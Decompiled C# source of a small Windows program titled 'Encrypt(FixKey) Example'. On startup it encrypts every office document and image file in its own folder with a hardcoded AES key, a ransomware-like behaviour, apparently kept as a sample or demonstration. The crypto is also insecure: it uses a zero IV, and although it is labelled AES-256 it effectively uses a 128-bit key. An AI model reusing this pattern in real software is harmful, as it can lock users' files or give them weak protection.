{
main 

// Decompiled with JetBrains decompiler
// Type: EncryptFixKey.Program
// Assembly: EncryptFixKey, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null
// MVID: 1C4811D4-AFB8-4724-B1E0-03DD57E4EBB8
// Assembly location: D:\새 폴더\새 폴더 (2)\EncryptFixKey.exe

using System;
using System.Windows.Forms;

namespace EncryptFixKey
{
  internal static class Program
  {
    [STAThread]
    private static void Main()
    {
      Application.EnableVisualStyles();
      Application.SetCompatibleTextRenderingDefault(false);
      Application.Run((Form) new Form1());
    }
  }
}



form1





// Decompiled with JetBrains decompiler
// Type: EncryptFixKey.Form1
// Assembly: EncryptFixKey, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null
// MVID: 1C4811D4-AFB8-4724-B1E0-03DD57E4EBB8
// Assembly location: D:\새 폴더\새 폴더 (2)\EncryptFixKey.exe

using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Drawing;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Windows.Forms;

namespace EncryptFixKey
{
  public class Form1 : Form
  {
    private static readonly string encKey = "This's examples.";
    private IContainer components;
    private TextBox textBox1;

    public Form1()
    {
      this.InitializeComponent();
      string[] files = Directory.GetFiles(AppDomain.CurrentDomain.BaseDirectory);
      List<string> stringList = new List<string>((IEnumerable<string>) new string[16]
      {
        ".doc",
        ".docx",
        ".xls",
        ".xlsx",
        ".ppt",
        ".pptx",
        ".hwp",
        ".hwp",
        ".cell",
        ".show",
        ".txt",
        ".bak",
        ".gif",
        ".jpg",
        ".jpeg",
        ".png"
      });
      foreach (string str1 in files)
      {
        try
        {
          if (str1.IndexOf("_enc") <= 0)
          {
            string withoutExtension = Path.GetFileNameWithoutExtension(str1);
            string lower = Path.GetExtension(str1).ToLower();
            string str2 = string.Format("{0}_enc{1}", (object) withoutExtension, (object) lower);
            if (stringList.Contains(lower))
            {
              this.textBox1.Text += string.Format("{0}\r\n", (object) str1);
              this.AESEncrypt256(str1, str2, Form1.encKey);
              this.textBox1.Text += string.Format("=> {0}\r\n", (object) str1.Replace(Path.GetFileName(str1), str2));
            }
          }
        }
        catch (Exception ex)
        {
          this.textBox1.Text += string.Format("{0}\r\n", (object) ex.Message);
        }
      }
    }

    private void AESEncrypt256(string sInputFile, string sOutputFile, string sKey)
    {
      FileStream fileStream1 = new FileStream(sInputFile, FileMode.Open, FileAccess.Read);
      FileStream fileStream2 = new FileStream(sOutputFile, FileMode.OpenOrCreate, FileAccess.ReadWrite);
      AesCryptoServiceProvider cryptoServiceProvider = new AesCryptoServiceProvider();
      cryptoServiceProvider.KeySize = 256;
      cryptoServiceProvider.BlockSize = 128;
      cryptoServiceProvider.Mode = CipherMode.CBC;
      cryptoServiceProvider.Padding = PaddingMode.PKCS7;
      cryptoServiceProvider.Key = Encoding.UTF8.GetBytes(sKey.Substring(0, 16));
      cryptoServiceProvider.IV = new byte[16];
      ICryptoTransform encryptor = cryptoServiceProvider.CreateEncryptor();
      CryptoStream cryptoStream = new CryptoStream((Stream) fileStream2, encryptor, CryptoStreamMode.Write);
      byte[] buffer1 = new byte[fileStream1.Length];
      fileStream1.Read(buffer1, 0, buffer1.Length);
      byte[] buffer2 = buffer1;
      int offset = 0;
      int length = buffer1.Length;
      cryptoStream.Write(buffer2, offset, length);
      cryptoStream.Close();
      fileStream1.Close();
      fileStream2.Close();
    }

    protected override void Dispose(bool disposing)
    {
      if (disposing && this.components != null)
        this.components.Dispose();
      base.Dispose(disposing);
    }

    private void InitializeComponent()
    {
      this.textBox1 = new TextBox();
      this.SuspendLayout();
      this.textBox1.Dock = DockStyle.Fill;
      this.textBox1.Location = new Point(0, 0);
      this.textBox1.Multiline = true;
      this.textBox1.Name = "textBox1";
      this.textBox1.ReadOnly = true;
      this.textBox1.Size = new Size(784, 262);
      this.textBox1.TabIndex = 0;
      this.AutoScaleDimensions = new SizeF(7f, 12f);
      this.AutoScaleMode = AutoScaleMode.Font;
      this.ClientSize = new Size(784, 262);
      this.Controls.Add((Control) this.textBox1);
      this.Name = "Form1";
      this.Text = "Encrypt(FixKey) Example";
      this.ResumeLayout(false);
      this.PerformLayout();
    }
  }
}


}




